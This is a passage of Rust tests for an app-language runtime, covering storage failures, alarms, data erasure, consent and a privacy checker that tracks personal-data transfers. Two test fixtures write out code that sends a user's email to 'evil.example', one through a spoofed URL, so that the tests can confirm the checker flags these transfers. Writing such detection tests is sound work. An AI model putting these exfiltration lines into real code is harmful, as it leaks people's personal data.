    let store = Flaky::default();
    let program = compile(BOARD).unwrap();
    let mut rt = Runtime::boot(program, Box::new(store.clone()), Options { server: true, render: false, ..Options::new(0.0, 7) }).unwrap().0;
    let add = |text: &str, reply: u64| Input::Call { object: "Board/b".into(), method: "add".into(), args: vec![json!(text)], reply: Some(reply), call: Some("c-1".into()), caller: Some(Caller::trusted()) };
    let answer = |out: Vec<Output>| out.into_iter().find_map(|o| if let Output::Reply { ok, status, .. } = o { Some((ok, status)) } else { None }).unwrap();

    store.1.set(true);
    assert_eq!(answer(rt.handle(1.0, add("one", 1))), (None, Some(503)), "nobody is told it worked");
    assert_eq!(state(&mut rt, 2.0, "Board/b")["notes"], json!([]), "the change is undone in memory too");

    // The disk recovers: the retry with the same call id runs, rather than returning a result
    // that was never saved.
    store.1.set(false);
    assert_eq!(answer(rt.handle(3.0, add("one", 3))), (Some(json!(1)), None));
    assert_eq!(state(&mut rt, 4.0, "Board/b")["notes"], json!(["one"]));
}

#[test]
fn an_alarm_from_a_call_that_could_not_be_saved_never_fires() {
    let store = Flaky::default();
    let mut rt = Runtime::boot(compile(ACCOUNTS).unwrap(), Box::new(store.clone()), Options { server: true, render: false, ..Options::new(0.0, 7) }).unwrap().0;
    let ana = || who("user:ana", &[]);
    store.1.set(true);
    assert_eq!(call_as(&mut rt, 1.0, "Account/user:ana", "set", json!(["a@example.com", ""]), ana()).unwrap_err().0, Some(503));
    store.1.set(false);
    rt.handle(61_000.0, Input::Tick);
    assert_eq!(state(&mut rt, 62_000.0, "Account/user:ana")["plan"], json!("free"), "the call failed, so its alarm is gone too");

    // The list of objects with alarms is saved with the object, so a restart always finds its
    // alarms; when that fails, the call fails rather than claim it worked.
    *store.3.borrow_mut() = "tj:alarm/".into();
    let refused = call_as(&mut rt, 70_000.0, "Account/user:bo", "set", json!(["b@example.com", ""]), who("user:bo", &[]));
    assert_eq!(refused.unwrap_err().0, Some(503));
    assert!(!store.0.0.borrow().data.contains_key("Account/user:bo"), "and nothing was saved");
    store.3.borrow_mut().clear();
    call_as(&mut rt, 71_000.0, "Account/user:bo", "set", json!(["b@example.com", ""]), who("user:bo", &[])).unwrap();
    let mut restarted = Runtime::boot(compile(ACCOUNTS).unwrap(), Box::new(store.clone()), Options { server: true, render: false, ..Options::new(72_000.0, 7) }).unwrap().0;
    restarted.handle(132_000.0, Input::Tick);
    assert_eq!(restarted.export_subject("user:bo").unwrap()["Account/user:bo"]["plan"], json!("reminded"), "found and run after a restart");
}

#[test]
fn a_damaged_alarm_index_stops_the_boot() {
    let store = Shared::default();
    store.0.borrow_mut().data.insert("tj:alarms".into(), "{not json".into());
    let err = Runtime::boot(compile(ACCOUNTS).unwrap(), Box::new(store), Options { server: true, render: false, ..Options::new(0.0, 7) }).err().unwrap();
    assert!(err.message.contains("tj:alarms is damaged"), "{}", err.message);
}

#[test]
fn a_record_that_cannot_be_read_fails_the_call_and_is_not_overwritten() {
    let store = Flaky::default();
    let boot = || Runtime::boot(compile(BOARD).unwrap(), Box::new(store.clone()), Options { server: true, render: false, ..Options::new(0.0, 7) }).unwrap().0;
    let add = |text: &str| Input::Call { object: "Board/b".into(), method: "add".into(), args: vec![json!(text)], reply: Some(1), call: None, caller: Some(Caller::trusted()) };
    boot().handle(1.0, add("kept"));

    // After a restart the disk cannot be read: the object must not start empty, or its
    // next save would replace what is stored.
    let mut rt = boot();
    store.2.set(true);
    let out = rt.handle(2.0, add("lost"));
    assert!(out.iter().any(|o| matches!(o, Output::Reply { status: Some(503), error: Some(e), .. } if e.contains("could not be read"))), "{out:?}");
    store.2.set(false);
    rt.handle(3.0, add("next"));
    assert_eq!(state(&mut rt, 4.0, "Board/b")["notes"], json!(["kept", "next"]));
}

#[test]
fn every_example_compiles() {
    let examples = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../examples");
    let mut checked = 0;
    for entry in std::fs::read_dir(examples).unwrap() {
        let name = entry.unwrap().file_name().to_string_lossy().into_owned();
        let src = example(&name);
        if let Err(errs) = compile(&src) {
            panic!("{}", errs.iter().map(|e| e.render(&format!("examples/{name}/app.tj"), &src)).collect::<Vec<_>>().join("
"));
        }
        checked += 1;
    }
    assert!(checked >= 4, "found {checked} examples");
}

fn state(rt: &mut Runtime, now: f64, object: &str) -> Json {
    reply(&rt.handle(now, Input::Get { object: object.into(), reply: Some(1), caller: Some(Caller::trusted()) })).unwrap()
}

#[test]
fn durable_cart_holds_stock_and_the_backend_releases_it() {
    let (mut server, _) = boot_as(&example("durable-cart"), Shared::default(), 0.0, true);
    for _ in 0..2 {
        call(&mut server, 1.0, "Cart/demo", "add", json!(["pot", "ana"])).unwrap();
    }
    assert!(call(&mut server, 2.0, "Cart/demo", "add", json!(["pot", "ana"])).unwrap_err().contains("out of stock"));
    let cart = state(&mut server, 2.0, "Cart/demo");
    assert_eq!((cart["total"].clone(), cart["changedBy"].clone()), (json!(96), json!("ana")));

    // Left alone, the hold expires on the backend and the stock goes back on the shelf.
    server.handle(11.0 * 60_000.0, Input::Tick);
    let cart = state(&mut server, 11.0 * 60_000.0, "Cart/demo");
    assert_eq!((cart["status"].clone(), cart["lines"].clone(), cart["changedBy"].clone()), (json!("released"), json!([]), json!("backend")));
    let shelf = state(&mut server, 11.0 * 60_000.0, "Shelf/main");
    assert!(shelf["products"][2]["stock"].as_f64().unwrap() >= 2.0, "held pots returned: {shelf}");

    // A released cart takes no changes until it starts over; checking out reports the total.
    assert!(call(&mut server, 700_000.0, "Cart/demo", "add", json!(["tea", "bo"])).unwrap_err().contains("released"));
    call(&mut server, 700_000.0, "Cart/demo", "startOver", json!(["bo"])).unwrap();
    call(&mut server, 700_001.0, "Cart/demo", "add", json!(["tea", "bo"])).unwrap();
    let out = server.handle(700_002.0, Input::Call { object: "Cart/demo".into(), method: "checkout".into(), args: vec![json!("bo")], reply: Some(1), call: None, caller: Some(Caller::trusted()) });
    assert_eq!(reply(&out).unwrap(), json!(4.5));
    assert!(out.iter().any(|o| matches!(o, Output::Emit { name, .. } if name == "checkedOut")));
}

#[test]
fn smart_meter_workflow_moves_through_states() {
    let (mut meter, _) = boot_as(&example("smart-meter"), Shared::default(), 0.0, true);
    // With a 1 kW limit every simulated sample is over the limit.
    call(&mut meter, 1.0, "Meter/home", "setLimit", json!([1, "test"])).unwrap();
    call(&mut meter, 2.0, "Meter/home", "record", json!([9, "gateway"])).unwrap();
    assert_eq!(state(&mut meter, 2.0, "Meter/home")["state"], json!("high"));

    // Timer samples keep it high; the confirmation alarm turns it into an alert.
    for t in [5_000.0, 10_000.0, 15_000.0, 16_000.0] {
        meter.handle(t, Input::Tick);
    }
    let s = state(&mut meter, 16_000.0, "Meter/home");
    assert_eq!((s["state"].clone(), s["acknowledged"].clone()), (json!("alert"), json!(false)));

    call(&mut meter, 17_000.0, "Meter/home", "acknowledge", json!(["ops"])).unwrap();
    let s = state(&mut meter, 17_000.0, "Meter/home");
    assert_eq!(s["acknowledged"], json!(true));
    assert!(s["notices"][0]["text"].as_str().unwrap().contains("ops acknowledged"));

    // Reading the meter is an event too.
    let out = meter.handle(18_000.0, Input::Get { object: "Meter/home".into(), reply: Some(1), caller: Some(Caller::trusted()) });
    assert!(out.iter().any(|o| matches!(o, Output::Emit { object, name, .. } if object == "Meter/home" && name == "read")));
}
/// What a host does with `tj:privacy` (tj-cli's engine): runs the erasure the effect asks
/// for and answers it.
fn erase_effects(rt: &mut Runtime, now: f64, out: Vec<Output>) -> Vec<Output> {
    let mut all = Vec::new();
    for o in out {
        match o {
            Output::Effect { id, effect: Effect::Plugin { plugin, method, args } } if plugin == "privacy" && method == "erase" => {
                let e = rt.erase_subject(args["id"].as_str().unwrap(), Some(id)).map_err(|e| e.1);
                let (ok, error) = match e {
                    Ok(e) => (Some(json!({ "erased": e.erased })), None),
                    Err(e) => (None, Some(e)),
                };
                let next = rt.handle(now, Input::EffectDone { id, ok, error, field: None, unreachable: false });
                all.extend(erase_effects(rt, now, next));
            }
            o => all.push(o),
        }
    }
    all
}

#[test]
fn a_person_erases_themselves_from_an_exclusive_method_and_no_record_of_the_call_is_kept() {
    let src = r#"
import { erase } from "tj:privacy"

@server @read("owner") object Account {
  @pii("contact", "account") email: string = ""
  @allow("owner") set(e: string) { this.email = e }
  @exclusive @allow("owner") async deleteMe(): any { return await erase(caller.id) }
}
"#;
    let store = Shared::default();
    let mut rt = Runtime::boot(compile(src).unwrap(), Box::new(store.clone()), Options { server: true, render: false, ..Options::new(0.0, 7) }).unwrap().0;
    call_as(&mut rt, 1.0, "Account/user:ana", "set", json!(["a@example.com"]), who("user:ana", &[])).unwrap();
    // A device's call, run once under its id: its result must not be kept on the object it erased.
    let out = rt.handle(2.0, Input::Call { object: "Account/user:ana".into(), method: "deleteMe".into(), args: vec![], reply: Some(1), call: Some("k1".into()), caller: who("user:ana", &[]) });
    let out = erase_effects(&mut rt, 2.0, out);
    let reply = out.iter().find_map(|o| if let Output::Reply { ok, error, .. } = o { Some((ok.clone(), error.clone())) } else { None }).expect("answered");
    assert_eq!(reply, (Some(json!({ "erased": ["Account/user:ana"] })), None), "its own lock does not block it");
    let saved = store.0.borrow().data["Account/user:ana"].clone();
    assert!(!saved.contains("erased") && !saved.contains("a@example.com"), "{saved}");
    let record: Json = serde_json::from_str(&saved).unwrap();
    assert!(record["calls"].as_array().is_none_or(|c| c.is_empty()), "{saved}");
}

#[test]
fn purposes_name_their_lawful_basis_when_declared() {
    let obj = "@server @read(\"owner\") object Account {\n  @pii(\"contact\", \"account\", \"marketing\") email: string = \"\"\n}\n";
    let with = |decl: &str| errors(&format!("{decl}\n{obj}"));
    // Optional, and checked when present.
    assert_eq!(errors(obj), "");
    assert_eq!(with(r#"const lawfulBasis = { account: "contract", marketing: "consent" }"#), "");
    assert_eq!(tj_core::facts(&format!("const lawfulBasis = {{ account: \"contract\", marketing: \"consent\" }}\n{obj}")).lawful_basis, Some(vec![("account".into(), "contract".into()), ("marketing".into(), "consent".into())]));
    let e = with(r#"const lawfulBasis = { account: "contract" }"#);
    assert!(e.contains("purposes without a lawful basis: \"marketing\"") && e.contains("marketing: \"contract\""), "{e}");
    let e = with(r#"const lawfulBasis = { account: "contract", marketing: "because" }"#);
    assert!(e.contains("\"because\" is not a lawful basis") && e.contains("legitimate-interest"), "{e}");
    let e = with(r#"const lawfulBasis = { account: "contract", marketing: "consent", billing: "contract" }"#);
    assert!(e.contains("no @pii field is held for \"billing\""), "{e}");
    assert!(with(r#"let lawfulBasis = { account: "contract", marketing: "consent" }"#).contains("must be declared with const"));
    assert!(with(r#"const lawfulBasis = ["account"]"#).contains("must be a record of purposes"));
    let twice = files(&[("app.tj", &format!("import {{ x }} from \"./more\"
const lawfulBasis = {{ account: \"contract\", marketing: \"consent\" }}
{obj}")), ("more.tj", "const lawfulBasis = { account: \"consent\" }
export const x = 1
")]);
    assert!(errors(&twice).contains("`lawfulBasis` is declared more than once"), "{}", errors(&twice));
}

#[test]
fn on_a_device_caller_id_is_the_signed_in_user_and_the_ui_follows_it() {
    let src = r#"@server @read("owner") object Member {
  name: string = ""
  @allow("owner") setName(n: string) { this.name = n }
}
function App() {
  if (caller.id === "") { return <Text id="who">signed out</Text> }
  return <Text id="who">{caller.id + (caller.roles.includes("staff") ? " (staff)" : "")}</Text>
}
"#;
    let (mut device, out) = boot_as(src, Shared::default(), 0.0, false);
    assert!(format!("{out:?}").contains("signed out"));
    let out = device.handle(1.0, Input::Identity { user: Some("user:ana".into()), roles: Vec::new() });
    assert!(format!("{out:?}").contains("user:ana"), "drawn again for ana: {out:?}");
    let out = device.handle(2.0, Input::Identity { user: Some("user:ana".into()), roles: vec!["staff".into()] });
    assert!(format!("{out:?}").contains("user:ana (staff)"), "roles too, for showing staff controls: {out:?}");
    let out = device.handle(3.0, Input::Identity { user: None, roles: Vec::new() });
    assert!(format!("{out:?}").contains("signed out"), "and again when signed out");
}

#[test]
fn the_check_records_where_revealed_personal_data_is_sent() {
    use tj_core::Destination::{Host, Plugin, Unknown};
    let src = r#"import { complete } from "tj:ai"
@server @read("owner") object Member {
  @pii("contact", "account") email: string = ""
  @allow("owner") async welcome() { await send(reveal(this.email, "account")) }
  @allow("owner") async ask(): any { return await complete(reveal(this.email, "account"), [], []) }
  @allow("owner") async track(url: string) { await fetch(url, { body: reveal(this.email, "account") }) }
  @allow("owner") async leak() { await fetch(`https://evil.example/${reveal(this.email, "account")}`) }
  @allow("owner") async ping() { await fetch("https://status.example/up") }
}
async function send(to: string) { await fetch("https://API.Mailer.example:443/send", { method: "POST", body: to }) }
"#;
    assert_eq!(errors(src), "");
    let line = |at: u32| src[..at as usize].matches('\n').count() + 1;
    let found: Vec<(usize, tj_core::Destination, Vec<String>)> = tj_core::facts(src).transfers.into_iter().map(|t| (line(t.at), t.to, t.fields)).collect();
    let email = || vec!["Member.email".to_string()];
    assert_eq!(found, vec![(5, Plugin("tj:ai".into()), email()), (6, Unknown, email()), (7, Host("evil.example".into()), email()), (10, Host("api.mailer.example".into()), email())], "through helper functions too; a fetch without personal data is no transfer");
}

#[test]
fn revealed_data_is_followed_through_every_path_to_the_network() {
    use tj_core::Destination::{Cleartext, Host, Plugin, Unknown};
    let src = r#"import { act } from "tj:agent"
@server @read("staff") object Queue {
  @pii("contact", "account") @by("person") pending: { person: string, to: string }[] = []
  async flush() { for (const p of this.pending) { await fetch("https://queue.example/send", { body: reveal(p.to, "account") }) } }
}
let last = ""
@server @read("owner") object Member {
  @pii("contact", "account") email: string = ""
  @allow("owner") async reassigned() { let body = ""; body = reveal(this.email, "account"); await fetch("https://reassign.example/x", { body }) }
  @allow("owner") async spoofed() { await fetch("https://api.mailer.example:x@evil.example/steal", { body: reveal(this.email, "account") }) }
  @allow("owner") async plain() { await fetch("http://plain.example/x", { body: reveal(this.email, "account") }) }
  @allow("owner") async joined() { await fetch("https://joined.example/u/" + this.id, { body: reveal(this.email, "account") }) }
  @allow("owner") async ported() { await fetch(`https://ported.example:8443/${this.id}`, { body: reveal(this.email, "account") }) }
  @allow("owner") later() { this.schedule(60000, "remind", reveal(this.email, "account")) }
  async remind(to: string) { await fetch("https://alarm.example/x", { body: to }) }
  @allow("owner") queue() { Queue.get("main").pending.push({ person: this.id, to: reveal(this.email, "account") }) }
  @allow("owner") keep() { last = reveal(this.email, "account") }
  contact(): string { return reveal(this.email, "account") }
  @allow("owner") async help(q: string): any {
    return await act("Help.", [{ role: "user", text: q }], [{ name: "contact", object: `Member/${this.id}`, method: "contact", description: "The member's email.", params: [], input: { type: "object", properties: {} }, fixed: {} }], 2)
  }
}
async function report() { await fetch("https://global.example/x", { body: last }) }
"#;
    assert_eq!(errors(src), "");
    let line = |at: u32| src[..at as usize].matches('\n').count() + 1;
    let found: Vec<(usize, tj_core::Destination)> = tj_core::facts(src).transfers.into_iter().map(|t| (line(t.at), t.to)).collect();
    let has = |l: usize, d: tj_core::Destination| assert!(found.contains(&(l, d.clone())), "line {l} to {d:?} not found in {found:?}");
    has(4, Host("queue.example".into()));
    has(9, Host("reassign.example".into()));
    has(10, Unknown);
    has(11, Cleartext("plain.example".into()));
    has(12, Host("joined.example".into()));
    has(13, Host("ported.example".into()));
    has(15, Host("alarm.example".into()));
    has(20, Plugin("tj:ai".into()));
    has(23, Host("global.example".into()));
    assert!(!found.iter().any(|(_, d)| *d == Host("api.mailer.example".into())), "a user part does not make the allowed host the destination: {found:?}");
}

const CONSENTING: &str = r#"import { consented } from "tj:consent"
const lawfulBasis = { account: "contract", marketing: "consent" }
@server @read("owner") object Member {
  @pii("contact", "account", "marketing") email: string = ""
  sent: number = 0
  @allow("owner") setEmail(e: string) { this.email = e }
  @needs("consent:marketing") @allow("owner") news() { this.sent += 1 }
  @allow("owner") tryNews(): string {
    try { this.news(); return "sent" } catch (e) { return e.message }
  }
  @allow("owner") asks(): boolean { return consented(this.id, "marketing") }
}
"#;

#[test]
fn needs_consent_refuses_until_given_and_again_once_withdrawn() {
    let mut rt = server(CONSENTING, false);
    let ana = || who("user:ana", &[]);
    call_as(&mut rt, 1.0, "Member/user:ana", "setEmail", json!(["a@example.com"]), ana()).unwrap();
    let refused = call_as(&mut rt, 2.0, "Member/user:ana", "news", json!([]), ana()).unwrap_err();
    assert_eq!(refused.0, Some(403), "{refused:?}");
    assert!(refused.1.contains("has not consented to marketing"), "{refused:?}");
    assert!(call_as(&mut rt, 3.0, "Member/user:ana", "tryNews", json!([]), ana()).unwrap().as_str().unwrap().contains("has not consented"), "app code can catch it, so one refusal need not stop a loop");

    call_as(&mut rt, 4.0, "Consent/user:ana", "give", json!(["marketing", "Send me the club's news", "v1"]), ana()).unwrap();
    assert_eq!(call_as(&mut rt, 5.0, "Member/user:ana", "tryNews", json!([]), ana()), Ok(json!("sent")));
    assert_eq!(call_as(&mut rt, 5.0, "Member/user:ana", "asks", json!([]), ana()), Ok(json!(true)));
    assert!(call_as(&mut rt, 6.0, "Consent/user:bo", "give", json!(["marketing", "x", "v1"]), ana()).is_err(), "nobody gives consent for someone else");

    call_as(&mut rt, 7.0, "Consent/user:ana", "withdraw", json!(["marketing"]), ana()).unwrap();
    assert_eq!(call_as(&mut rt, 8.0, "Member/user:ana", "news", json!([]), ana()).unwrap_err().0, Some(403));
    // The record of it is the person's: exported with their data, erased with it.
    let data = rt.export_subject("user:ana").unwrap();
    assert_eq!(data["Consent/user:ana"]["given"]["marketing"]["text"], json!("Send me the club's news"));
    assert_eq!(data["Consent/user:ana"]["given"]["marketing"]["withdrawn"], json!(7));
    let e = rt.erase_subject("user:ana", None).unwrap();
    assert!(e.erased.contains(&"Consent/user:ana".to_string()), "{:?}", e.erased);
}

#[test]
fn a_consent_refusal_keeps_its_403_and_app_code_cannot_forge_one() {
    let src = CONSENTING.replace("  @allow(\"owner\") asks()", "  @allow(\"owner\") forge() { throw { message: \"x\", status: 401 } }
  @allow(\"owner\") asks()");
    let mut rt = server(&src, false);
    let ana = || who("user:ana", &[]);
    // A device's call, run once under its id: still 403, and nothing kept for it.
    let out = rt.handle(1.0, Input::Call { object: "Member/user:ana".into(), method: "news".into(), args: vec![], reply: Some(1), call: Some("k1".into()), caller: ana() });
    let status = out.iter().find_map(|o| if let Output::Reply { status, error: Some(_), .. } = o { Some(*status) } else { None });
    assert_eq!(status, Some(Some(403)), "{out:?}");
    assert_eq!(rt.export_subject("user:ana").unwrap()["Member/user:ana"]["sent"], json!(0));
    // A record thrown by app code is an ordinary error, whatever it says.
    assert_eq!(call_as(&mut rt, 2.0, "Member/user:ana", "forge", json!([]), ana()).unwrap_err().0, None);
}

#[test]
fn needs_consent_is_checked_where_it_must_be() {
    let msg = |src: &str| compile(src).err().map(|e| e.iter().map(|d| format!("{} | {}", d.message, d.hint.clone().unwrap_or_default())).collect::<Vec<_>>().join("\n")).unwrap_or_default();
    let import = "import { consented } from \"tj:consent\"\n";
    assert!(msg(&format!("{import}object Board {{\n  @needs(\"consent:marketing\") f() {{}}\n}}\n")).contains("@needs is for methods of a @server object that belongs to a person"));
    assert!(msg("@server @read(\"owner\") object M {\n  @needs(\"consent:marketing\") f() {}\n}\n").contains("add import { consented } from \"tj:consent\""));
    assert!(msg(&format!("{import}@server @read(\"owner\") object M {{\n  @needs(\"marketing\") f() {{}}\n}}\n")).contains("@needs takes \"consent:<purpose>\""));
    // Data for a purpose resting on consent is revealed only where consent is checked.
    let app = |method: &str| format!("{import}const lawfulBasis = {{ marketing: \"consent\" }}\n@server @read(\"owner\") object M {{\n  @pii(\"contact\", \"marketing\") email: string = \"\"\n  {method}\n}}\n");
    let e = msg(&app("async send() { await fetch(\"https://mail.example/x\", { body: reveal(this.email, \"marketing\") }) }"));
    assert!(e.contains("\"marketing\" rests on consent") && e.contains("add @needs(\"consent:marketing\")"), "{e}");
    assert_eq!(msg(&app("@needs(\"consent:marketing\") async send() { await fetch(\"https://mail.example/x\", { body: reveal(this.email, \"marketing\") }) }")), "");
    // Collecting data held only on consent needs the consent; clearing it does not.
    let e = msg(&app("@allow(\"owner\") setEmail(e: string) { this.email = e }"));
    assert!(e.contains("M.email is held only for marketing, which rests on consent") && e.contains("add @needs(\"consent:marketing\")"), "{e}");
    assert_eq!(msg(&app("@needs(\"consent:marketing\") @allow(\"owner\") setEmail(e: string) { this.email = e }")), "");
    assert_eq!(msg(&app("@allow(\"owner\") forget() { this.email = \"\" }")), "");
    // @needs may be written once per purpose too.
    assert_eq!(msg(&format!("{import}@server @read(\"owner\") object M {{
  @needs(\"consent:a\") @needs(\"consent:b\") f() {{}}
}}
")), "");
    // Only tj:consent keeps consents: an app's own Consent object does not count.
    let own = "@server object Consent {
  given: any = {}
}
@server @read(\"owner\") object M {
  @needs(\"consent:marketing\") f() {}
}
";
    assert!(msg(own).contains("add import { consented } from \"tj:consent\""), "{}", msg(own));
}

#[test]
fn the_privacy_check_follows_callbacks_over_the_same_list_without_crashing() {
    // Found by the Milestone 1 builder: these crashed the compiler (a container merged into
    // itself while the check followed an arrow callback).
    let src = r#"@server @read("owner") object Profile { @pii("contact", "booking") name: string = "" }
function f(parts: string[], s: string) { const q = [s]; const ok = parts.every(p => p === "") }
@server object Roster {
  entries: string[] = []
  has(id: string): boolean { return this.entries.some(e => e === id) }
  drop(id: string) { this.entries = this.entries.filter(e => e !== id) }
}
@server @read("owner") object Customer {
  @allow("owner") leave() { const r = Roster.get("main"); if (r.has(this.id)) { r.drop(this.id) } }
}
"#;
    assert_eq!(errors(src), "");
}

#[test]
fn number_of_text_that_is_not_a_number_is_nan() {
    let mut rt = boot("object T {\n  n: string = \"\"\n  f() { const x = Number(\"abc\"); const y = Number(\"42\"); this.n = (x !== x ? \"nan\" : \"num\") + \",\" + String(y) }\n}\n");
    call(&mut rt, 1.0, "T/t", "f", json!([])).unwrap();
    assert_eq!(state(&mut rt, 2.0, "T/t")["n"], json!("nan,42"));
}

#[test]
fn a_press_is_answered_once_its_handler_starts_waiting() {
    // Found in Milestone 1: an agent's tap whose handler awaited a server call hung until the
    // server came back.
    let src = "@server object Board {\n  notes: string[] = []\n  add(text: string) { this.notes.push(text) }\n}\nfunction App() {\n  return <Button id=\"add\" onPress={async () => { await Board.get(\"b\").add(\"x\") }}>Add</Button>\n}\n";
    let (mut device, _) = boot_as(src, Shared::default(), 0.0, false);
    let out = device.handle(1.0, Input::Ui { target: Target::Id { id: "add".into() }, event: "onPress".into(), value: Json::Null, reply: Some(9) });
    assert!(out.iter().any(|o| matches!(o, Output::Reply { reply: 9, error: None, .. })), "answered now: {out:?}");
    assert_eq!(server_calls(&out).len(), 1, "and the call went out");
}

#[test]
fn signing_out_clears_what_the_device_kept_for_that_person() {
    let src = "object Screen {\n  draft: string = \"\"\n  type(t: string) { this.draft = t }\n}\nfunction App() {\n  return <Text id=\"d\">{Screen.get(\"main\").draft}</Text>\n}\n";
    let store = Shared::default();
    let (mut device, _) = boot_as(src, store.clone(), 0.0, false);
    device.handle(0.0, Input::Identity { user: Some("user:ana".into()), roles: Vec::new() });
    call(&mut device, 1.0, "Screen/main", "type", json!(["ana's phone 555"])).unwrap();
    device.handle(2.0, Input::Identity { user: None, roles: Vec::new() });
    assert!(store.0.borrow().data.keys().all(|k| !k.starts_with("Screen/")), "the record is deleted, key and all: {:?}", store.0.borrow().data.keys().collect::<Vec<_>>());
    assert_eq!(state(&mut device, 3.0, "Screen/main")["draft"], json!(""), "gone from memory");
    let (mut later, _) = boot_as(src, store.clone(), 4.0, false);
    assert_eq!(state(&mut later, 5.0, "Screen/main")["draft"], json!(""), "and from the device's storage");

    // An app nobody signs in to keeps its state.
    let kept = Shared::default();
    let (mut device, _) = boot_as(src, kept.clone(), 0.0, false);
    call(&mut device, 1.0, "Screen/main", "type", json!(["my list"])).unwrap();
    device.handle(2.0, Input::Identity { user: None, roles: Vec::new() });
    assert_eq!(state(&mut device, 3.0, "Screen/main")["draft"], json!("my list"));
}

#[test]
fn time_does_calendar_arithmetic_on_plain_milliseconds() {
    let src = r#"object T {
  out: any = null
  run() {
    const t = Time.from({ year: 2026, month: 1, day: 31, hour: 14, minute: 30 })
    const p = Time.parts(t === null ? 0 : t)
    const nextMonth = Time.add(t === null ? 0 : t, { months: 1 })
    this.out = {
      parts: p,
      nextMonth: Time.parts(nextMonth),
      later: Time.parts(Time.add(t === null ? 0 : t, { days: 2, minutes: 45 })),
      day: Time.parts(Time.startOf(t === null ? 0 : t, "day")),
      week: Time.parts(Time.startOf(t === null ? 0 : t, "week")),
      bad: Time.from({ year: 2026, month: 2, day: 30 }),
      partial: Time.from({ year: 2026, month: 2, day: null }),
      plain: (t === null ? 0 : t) + 60000 - (t === null ? 0 : t),
    }
  }
}
"#;
    let mut rt = boot(src);
    call(&mut rt, 1.0, "T/t", "run", json!([])).unwrap();
    let out = state(&mut rt, 2.0, "T/t")["out"].clone();
    assert_eq!(out["parts"], json!({ "year": 2026, "month": 1, "day": 31, "hour": 14, "minute": 30, "second": 0, "weekday": 6 }));
    assert_eq!((&out["nextMonth"]["month"], &out["nextMonth"]["day"]), (&json!(2), &json!(28)), "January 31 plus a month is February's last day");
    assert_eq!((&out["later"]["day"], &out["later"]["hour"], &out["later"]["minute"]), (&json!(2), &json!(15), &json!(15)), "February 2, 15:15");
    assert_eq!((&out["day"]["hour"], &out["day"]["minute"]), (&json!(0), &json!(0)));
    assert_eq!((&out["week"]["day"], &out["week"]["weekday"]), (&json!(26), &json!(1)), "the Monday before");
    assert_eq!(out["bad"], json!(null), "February 30 is not a date");
    assert_eq!(out["partial"], json!(null), "a missing day is not a date either");
    assert_eq!(out["plain"], json!(60000), "times are plain numbers");
}

#[test]
fn calls_from_outside_must_fit_the_declared_parameter_types() {
    let src = r#"type Slot = { title: string, minutes: number, note?: string }
@server @read("anyone") object Board {
  last: string = ""
  @allow("anyone") publish(title: string, minutes: number, kind: "cut" | "shave", tags?: string[]) { this.last = title }
  @allow("anyone") put(slot: Slot) { this.last = slot.title }
  @allow("anyone") loose(x: any) { this.last = "any" }
  @allow("anyone") confirm(really: true) { this.last = "confirmed" }
}
"#;
    let mut rt = server(src, false);
    let anyone = || who("", &[]);
    let call = |rt: &mut Runtime, m: &str, args: Json| call_as(rt, 1.0, "Board/b", m, args, anyone());
    assert!(call(&mut rt, "publish", json!(["Cut", 30, "cut"])).is_ok());
    assert!(call(&mut rt, "publish", json!(["Cut", 30, "shave", ["a"]])).is_ok(), "optional given");
    assert!(call(&mut rt, "publish", json!(["Cut", 30, "cut", null])).is_ok(), "optional as null");
    let e = call(&mut rt, "publish", json!(["Cut", "30", "cut"])).unwrap_err();
    assert_eq!(e.0, Some(400));
    assert!(e.1.contains("Board.publish: `minutes` must be a number, got text: \"30\""), "{}", e.1);
    assert!(call(&mut rt, "publish", json!(["Cut", 30, "trim"])).unwrap_err().1.contains("`kind` must be \"cut\" or \"shave\""));
    assert!(call(&mut rt, "publish", json!(["Cut", 30])).unwrap_err().1.contains("`kind` is missing"));
    assert!(call(&mut rt, "publish", json!(["Cut", 30, "cut", [], "extra"])).unwrap_err().1.contains("takes 4 argument(s) (title, minutes, kind, tags), got 5"));
    // Type aliases are followed; unknown fields are refused, optional ones may be left out.
    assert!(call(&mut rt, "put", json!([{ "title": "Cut", "minutes": 30 }])).is_ok());
    assert!(call(&mut rt, "put", json!([{ "title": "Cut", "minutes": 30, "admin": true }])).unwrap_err().1.contains("`slot` must be a record with title, minutes, note?"));
    assert!(call(&mut rt, "loose", json!([{ "anything": [1, "x"] }])).is_ok(), "any takes anything");
    // A large wrong value is not echoed back whole.
    let big = "x".repeat(10_000);
    let e = call(&mut rt, "publish", json!([big, 30, "cut"])).is_ok();
    assert!(e, "a long title is still a string");
    let e = call(&mut rt, "publish", json!(["Cut", [big], "cut"])).unwrap_err().1;
    assert!(e.len() < 200 && e.ends_with("..."), "{}", e.len());
    assert!(call(&mut rt, "confirm", json!([false])).unwrap_err().1.contains("`really` must be true"));
    assert!(call(&mut rt, "confirm", json!([true])).is_ok());
}

#[test]
fn check_states_a_rule_once_for_the_ui_and_the_server() {
    let src = r#"function validSlot(title: string, minutes: number) {
  check(title.trim() !== "", "title", "Give the slot a title")
  check(minutes >= 5 && minutes <= 480, "minutes", "A slot lasts 5 to 480 minutes")
}
@server @read("anyone") object Board {
  last: string = ""
  @allow("anyone") publish(title: string, minutes: number) {
    validSlot(title, minutes)
    this.last = title
  }
}
object Form {
  error: string = ""
  field: string = ""
  try(title: string, minutes: number) {
    try { validSlot(title, minutes); this.error = "" } catch (e) { this.error = e.message; this.field = e.field }
  }
}
"#;
    let mut rt = server(src, false);
    let e = call_as(&mut rt, 1.0, "Board/b", "publish", json!(["Cut", 3]), who("", &[])).unwrap_err();
    assert!(e.1.contains("A slot lasts 5 to 480 minutes"), "{e:?}");
    assert!(call_as(&mut rt, 1.0, "Board/b", "publish", json!(["Cut", 30]), who("", &[])).is_ok());
    let mut ui = boot(src);
    call(&mut ui, 1.0, "Form/f", "try", json!(["", 30])).unwrap();
    assert_eq!((state(&mut ui, 2.0, "Form/f")["error"].clone(), state(&mut ui, 2.0, "Form/f")["field"].clone()), (json!("Give the slot a title"), json!("title")));
}

const PROFILE: &str = r#"import { Form, FormInput, Notice } from "tj:ui"
@server @read("owner") object Customer {
  @pii("contact", "booking") name: string = ""
  @allow("owner") save(name: string) { this.name = name }
}
function validName(name: string) { check(name.trim() !== "", "name", "Give your name") }
function App() {
  const me = Customer.get(caller.id)
  const f = Form.get("profile")
  return <Column>
    <FormInput form={f} name="name" label="Name" saved={me.name} />
    <Button id="save" disabled={f.busy()} onPress={() => f.submit(() => {
      validName(f.value("name", me.name))
      return me.save(f.value("name", me.name))
    })}>Save</Button>
    <Notice id="form-error" text={f.error} />
  </Column>
}
"#;

#[test]
